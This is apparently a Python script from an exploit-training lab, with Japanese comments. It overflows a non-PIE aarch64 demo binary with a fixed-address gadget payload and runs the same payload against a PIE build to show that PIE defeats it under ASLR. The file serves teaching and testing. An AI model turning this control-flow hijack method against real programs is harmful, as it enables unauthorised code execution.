"""ASLR 有効。それでも No PIE なら固定アドレスで届く（PIE との対照つき）（Lv2）。"""

from .common import *

from . import marker as stage_marker


from .expect import run_simple

def run_level2_contrast() -> bool:
    """ASLR が何に効くのかを、PIE の有無だけで切り分ける。

    hello_aarch64 は No PIE なので、ASLR が有効でも .text のアドレスは固定。
    同じペイロードを PIE 版（hello_aarch64_pie）に撃つと、ベースが毎回変わるので届かない。
    """
    fixed = ELF(binary("hello_aarch64"), checksec=False).symbols["gadget_exec_cmd_lv2"]
    payload = b"A" * OFFSET + p64(fixed)
    log.info(f"固定アドレス {fixed:#x} を両方に撃つ")

    def shoot(bin_name, tries=1):
        """固定アドレスを1回撃つ。qemu 越しは遅いので、タイムアウト殺し（-9）はやり直す。"""
        st, out = None, ""
        for _ in range(tries):
            io = process(binary(bin_name), aslr=True)
            io.sendline(payload)
            io.shutdown("send")
            out = io.recvall(timeout=10).decode(errors="replace")
            st = io.poll()
            io.close()
            if st != -9:            # -9 は pwntools のタイムアウト殺し。判定に使わない
                break
        return st, out

    st, out = shoot("hello_aarch64")
    ok_no_pie = stage_marker(2) in out
    log.info(f"no-pie: exit={st} 乗っ取り={'成功' if ok_no_pie else '失敗'}")

    # 固定アドレスは PIE ベースと無関係なので SIGSEGV で死ぬ。qemu 越しの遅さで
    # -9（タイムアウト）になることがあるため、最大3回まで試す。
    st, out = shoot("hello_aarch64_pie", tries=3)
    # SIGSEGV だけだと「別の理由で落ちた」も通る。殴った先が勝っていないこと（marker が
    # 出ていないこと）も条件にする。
    ok_pie = st == -11 and stage_marker(2) not in out
    log.info(f"pie: exit={st} 乗っ取り={'成功' if stage_marker(2) in out else '失敗'}")
    results = {"no-pie": ok_no_pie, "pie": ok_pie}

    log.info("Lv2 対照: ASLR 下で No PIE は固定アドレスで届き、PIE のみが 1 フラグ差で届かない（PIE の効果）")
    return results["no-pie"] and results["pie"]


def run() -> bool:
    """本体（固定アドレスが届くか）と対照（PIE/NX）の両方を見る。"""
    return run_simple(2) and run_level2_contrast()
